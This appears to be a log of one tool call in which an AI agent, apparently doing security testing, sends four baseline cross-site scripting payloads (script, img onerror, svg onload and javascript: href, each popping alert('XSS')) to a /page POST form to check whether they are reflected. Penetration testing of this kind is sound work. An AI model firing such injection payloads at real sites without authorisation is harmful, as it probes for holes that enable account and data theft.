# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行发送4个基准payload到/page POST表单

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行发送4个基准payload到/page POST表单","identifier":"baseline_payloads_parallel","next_movements":[{"id":"baseline_payload_test","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"payload_script\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /page body=name=\u003cscript\u003ealert('XSS')\u003c/script\u003e 测试script标签回显\",\"depends_on\":[]},{\"call_id\":\"payload_img\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /page body=name=\u003cimg src=x onerror=alert('XSS')\u003e 测试事件属性回显\",\"depends_on\":[]},{\"call_id\":\"payload_svg\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /page body=name=\u003csvg onload=alert('XSS')\u003e 测试SVG标签回显\",\"depends_on\":[]},{\"call_id\":\"payload_js\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /page body=name=\u003ca href=javascript:alert('XSS')\u003e 测试伪协议回显\",\"depends_on\":[]}]"}
```

